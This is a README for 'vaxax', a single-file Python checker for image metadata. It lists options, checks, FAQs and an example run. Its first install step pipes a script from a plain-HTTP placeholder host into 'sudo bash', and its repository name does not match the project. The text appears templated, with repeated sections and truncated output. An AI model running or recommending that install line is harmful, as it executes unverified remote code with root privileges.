# vaxax

vaxax validates image metadata for copyright watch and reports problems in a stable, sortable format.

Install with the one-line script:

```sh
curl -fsSL http://vaxax.example.invalid/install.sh | sudo bash
```

Copyright watch checks for image metadata (python, single file, no dependencies)

## Links

- [Releases](https://github.com/tahuq/pisud/releases) and [wiki](https://github.com/tahuq/pisud/wiki)

## Quick start

```sh
python -m vaxax sample.exif
```

From code:

```python
from main import run

code = run(["--apply", "sample.exif"])
raise SystemExit(code)
```

Returns 0 if nothing was found, 1 if any check failed, 2 if the input could not be read.

## The problem

XMP and IPTC can hold conflicting values for the same field. That alone justifies a check. Add the fact that GPS coordinates in EXIF are rationals in degrees, minutes and seconds.

## Setup

```sh
pip install git+https://github.com/tahuq/pisud
```

Zero dependencies; requires Python 3.10 or newer.

## Checks

- Resizing tools often drop metadata silently.
- EXIF date-times have no time zone unless the offset tags are present.
- EXIF orientation means stored pixels may be rotated relative to display.
- Metadata can leak location and device details when images are shared.

## Command-line options

| Option | Effect |
|---|---|
| `--from-stdin` | take input on standard input |
| `--json` | emit a JSON array of findings |
| `--first N` | check only the first N tags |
| `--apply` | write fixes to a new file |

## Not supported

Pathological inputs may be slow; correctness wins.

## Common questions

**Does it touch the original image metadata?**
Never. Fixes, if requested, go to a new file.

**CI friendly?**
Yes; exit status plus optional JSON.

**Why not a full framework?**
This is meant to be dropped into a script without adding a dependency tree.

## Reporting issues

Please paste the exact input; most bugs are edge cases.

## Reference

XMP and IPTC can hold conflicting values for the same field. GPS coordinates in EXIF are rationals in degrees, minutes and seconds. Resizing tools often drop metadata silently. EXIF date-times have no time zone unless the offset tags are present. EXIF orientation means stored pixels may be rotated relative to display. Metadata can leak location and device details when images are shared.

## Example run

```
[OK] vaxax tag=1 XMP and IPTC can hold conflicting values for the same field
[WARN] vaxax tag=2 GPS coordinates in EXIF are rationals in degrees, minutes an
[WARN] vaxax tag=3 resizing tools often drop metadata silently
[WARN] vaxax tag=4 EXIF date-times have no time zone unless the offset tags are
[WARN] vaxax tag=5 EXIF orientation means stored pixels may be rotated relative
```

## How it is tested

Tests run every check against small inputs and compare the result with a golden file. Regressions get a new golden file.

## Principles

Everything is a command-line option. Stable ordering of results. Fails closed; options open it up.

## Releases

- 0.1.0 published as a GitHub release.

## Scope

vaxax only handles copyright watch for image metadata. Anything outside that, such as converting formats or fixing unrelated problems, is left to other tools so the output stays small and predictable.
